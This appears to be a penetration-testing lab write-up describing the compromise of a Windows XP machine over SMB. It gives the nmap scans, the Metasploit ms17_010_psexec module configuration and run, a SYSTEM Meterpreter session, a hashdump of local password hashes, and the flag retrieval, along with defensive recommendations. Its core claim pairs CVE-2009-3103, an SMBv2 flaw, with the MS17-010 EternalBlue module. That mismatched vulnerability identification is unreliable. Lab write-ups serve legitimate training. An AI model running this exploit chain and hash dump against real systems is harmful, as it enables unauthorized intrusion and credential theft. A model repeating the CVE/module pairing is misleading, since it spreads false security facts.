# ATOM – Cybersecurity Lab

## 📌 Overview

Atom is a hands-on Windows penetration testing lab focused on network enumeration, SMB vulnerability assessment, remote code execution, Metasploit exploitation, and Windows post-exploitation.

The objective was to identify exposed SMB services, investigate an outdated SMBv2 implementation, identify the associated vulnerability (CVE-2009-3103), exploit the vulnerable service using the Metasploit Framework, establish a Meterpreter session, obtain NT AUTHORITY\SYSTEM privileges, dump local password hashes, and retrieve the final flag from the target machine.

## 🎯 Objectives

- Identify open ports and running services.
- Perform full TCP port scanning using Nmap.
- Enumerate exposed Windows networking services.
- Identify SMB running on port 445.
- Perform SMB vulnerability assessment using Nmap NSE scripts.
- Identify the SMB vulnerability CVE-2009-3103.
- Search for suitable SMB exploitation modules in Metasploit.
- Identify the `ms17_010_psexec` exploitation module.
- Configure and execute the Metasploit module.
- Exploit the vulnerable SMB service.
- Establish a Meterpreter session.
- Obtain NT AUTHORITY\SYSTEM access.
- Enumerate Windows user accounts.
- Dump local password hashes using Hashdump.
- Search the Windows filesystem for the final flag.
- Retrieve the final flag from the Ninja user's Desktop.

## 🖥️ Lab Information

| Detail | Information |
| ------------------- | -------------------------------- |
| Machine Name | Atom |
| Hostname | Atom |
| Target IP | `10.0.0.75` |
| Operating System | Windows XP (NT 5.1) |
| Domain | N/A |
| Initial Credentials | Not provided in the report |
| Final Access | `NT AUTHORITY\SYSTEM` |
| Main Services | MSRPC, NetBIOS-SSN, SMB |
| Open Ports | 135, 139, 445 |
| Vulnerability | CVE-2009-3103 |
| Exploitation Framework | Metasploit |
| Exploitation Module | `exploit/windows/smb/ms17_010_psexec` |
| Access Method | Meterpreter |
| Final Flag Location | `C:\Documents and Settings\Ninja\Desktop\flag.txt` |

## 🛠️ Tools Used

- **Nmap** – Network and port scanning
- **Nmap NSE Scripts** – SMB vulnerability detection
- **Metasploit Framework** – Vulnerability exploitation
- **MS17-010 PSEXEC** – SMB exploitation module
- **Meterpreter** – Remote access and post-exploitation
- **Hashdump** – Windows password hash extraction
- **Windows Command Prompt** – Filesystem enumeration
- **Windows Commands** – User and system investigation

## 🔍 Methodology

### 1. Network Enumeration – Nmap

Performed a full TCP port scan against the target machine to identify open ports and running services.

```bash
nmap -p- 10.0.0.75
```

The scan identified three open ports associated with Windows networking services.

**Open ports identified:**

| Port | Service |
| ---- | ---------------- |
| 135 | MSRPC |
| 139 | NetBIOS-SSN |
| 445 | Microsoft-DS / SMB |

The presence of SMB on port 445 indicated a potential attack surface that required further security assessment.

### 2. SMB Vulnerability Enumeration – Nmap NSE

Since SMB was exposed on port 445, performed vulnerability detection using Nmap's SMB vulnerability scripts.

```bash
nmap -p445 --script "smb-vuln-*" 10.0.0.75
```

The Nmap script scan identified an outdated SMBv2 implementation associated with:

```text
CVE-2009-3103
```

This vulnerability can allow remote code execution on affected Windows systems.

**Finding:**

The target's SMB service was identified as vulnerable, making it a potential candidate for remote exploitation.

### 3. Metasploit Module Enumeration

After identifying the SMB vulnerability, searched the Metasploit Framework for suitable exploitation modules.

Started Metasploit:

```bash
msfconsole
```

Searched for EternalBlue-related modules:

```text
msf > search Eternalblue
```

The search results included the following module:

```text
exploit/windows/smb/ms17_010_psexec
```

The module was identified as a suitable option for exploiting the vulnerable SMB service.

It belongs to the MS17-010 family of SMB remote code execution exploits.

### 4. Metasploit Module Selection

Selected the identified exploitation module.

```text
msf > use 10
```

The module selected from the search results was:

```text
exploit/windows/smb/ms17_010_psexec
```

The module was used to target the vulnerable Windows SMB service.

### 5. Exploitation Configuration

Configured the target IP address using the RHOSTS option.

```text
set rhosts 10.0.0.75
```

**Target configuration:**

| Parameter | Value |
| --------- | ------------------------------ |
| Module | `exploit/windows/smb/ms17_010_psexec` |
| RHOSTS | `10.0.0.75` |
| Target Service | SMB |
| Target Port | 445 |

After configuring the target, executed the exploit.

```text
run
```

### 6. SMB Exploitation – Remote Code Execution

Executed the configured Metasploit module against the target.

The exploitation process successfully abused the vulnerable SMB service.

According to the report, the exploit overwrote a kernel structure to obtain a SYSTEM-level session directly.

The exploitation was successful, and Metasploit opened a Meterpreter session.

**Finding:**

Successfully achieved remote code execution on the target Windows machine through the vulnerable SMB service.

### 7. Meterpreter Session Establishment

After successful exploitation, obtained a Meterpreter session on the target.

Verified the current user identity using:

```text
getuid
```

**Output:**

```text
NT AUTHORITY\SYSTEM
```

The output confirmed that the Meterpreter session was running with SYSTEM privileges.

Unlike some penetration testing scenarios that require a separate privilege escalation stage, this exploitation provided SYSTEM-level access directly.

### 8. Windows Privilege Verification

Verified the security context of the established Meterpreter session.

The successful `getuid` result confirmed:

```text
NT AUTHORITY\SYSTEM
```

This indicated that the exploitation had provided the highest local Windows security context.

Successfully obtained complete administrative-level control over the target machine.

### 9. Post-Exploitation – Password Hash Enumeration

After obtaining SYSTEM access, performed post-exploitation activities to investigate local Windows accounts.

Used Meterpreter's built-in Hashdump functionality:

```text
hashdump
```

The command extracted password hashes belonging to local Windows user accounts.

**Accounts identified in the report:**

- Administrator
- Atom
- Guest
- HelpAssistant
- Ninja

The extracted hashes provided additional information about the local authentication environment.

### 10. Windows Filesystem Enumeration

Opened a Windows command shell from the Meterpreter session.

Used the Windows `dir` command to search the filesystem for the flag file.

```cmd
dir "flag.txt" /s
```

The recursive search identified the flag file inside the Ninja user's Desktop directory.

**Discovered location:**

```text
C:\Documents and Settings\Ninja\Desktop\flag.txt
```

This location was identified as the final flag destination.

### 11. Final Flag Retrieval

Navigated to the discovered directory:

```cmd
cd "C:\Documents and Settings\Ninja\Desktop"
```

Listed the directory contents:

```cmd
dir
```

Identified the following file:

```text
flag.txt
```

Read the contents using the Windows `type` command:

```cmd
type flag.txt
```

**Final Flag:**

```text
55f6e3a2b3bb12b83432bf090e53fedc
```

Successfully retrieved the final flag and completed the Atom penetration testing lab.

## 📸 Screenshots

Recommended evidence to include:

1. Nmap full TCP port scan
2. Open ports identification (135, 139, 445)
3. SMB service enumeration
4. Nmap SMB vulnerability scan
5. CVE-2009-3103 vulnerability identification
6. Metasploit EternalBlue module search
7. `ms17_010_psexec` module selection
8. RHOSTS configuration
9. Metasploit exploit execution
10. Successful Meterpreter session
11. SYSTEM identity verification using getuid
12. Hashdump execution
13. Extracted Windows user account hashes
14. Windows command shell access
15. Recursive flag file search
16. Ninja Desktop directory discovery
17. Final flag retrieval

## 📚 Key Skills Demonstrated

- Network Enumeration
- Full TCP Port Scanning
- Nmap Service Detection
- SMB Enumeration
- Windows Service Enumeration
- Nmap NSE Vulnerability Scanning
- SMB Vulnerability Assessment
- CVE Research
- CVE-2009-3103 Analysis
- Metasploit Framework
- MS17-010 Exploitation
- EternalBlue/EternalRomance Module Research
- Remote Code Execution
- Meterpreter Session Management
- Windows System Access
- SYSTEM Privilege Verification
- Windows Post-Exploitation
- Password Hash Extraction
- Hashdump
- Windows User Enumeration
- Windows Filesystem Enumeration
- Security Documentation

## ⚠️ Security Findings

| Finding | Security Impact |
| ------------------------------------ | ------------------------------------------- |
| Exposed SMB service on port 445 | Provides an attack surface for remote attacks |
| Outdated SMBv2 implementation | May expose the system to known vulnerabilities |
| CVE-2009-3103 vulnerability | Potential remote code execution |
| Vulnerable Windows SMB configuration | May allow unauthorized system compromise |
| SYSTEM-level remote access | Complete compromise of the target machine |
| Exposed local password hashes | May enable offline password auditing and credential compromise |

## 🔐 Security Recommendations

- Apply security patches for known SMB vulnerabilities.
- Upgrade unsupported Windows operating systems.
- Disable outdated SMB implementations.
- Restrict SMB access to trusted networks.
- Block unnecessary SMB exposure at network boundaries.
- Enable appropriate firewall rules.
- Monitor suspicious SMB connections and exploitation attempts.
- Implement endpoint detection and response.
- Protect local account credentials and password hashes.
- Use strong password policies.
- Perform regular vulnerability assessments.
- Maintain an updated operating system and security configuration.

## ⚠️ Disclaimer

This project was performed in a controlled cybersecurity training environment for educational purposes.

The techniques demonstrated are intended for authorized penetration testing, security research, and vulnerability assessment.

All security testing should be conducted only on systems you own or have explicit authorization to assess.

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Linux Security | Windows Security
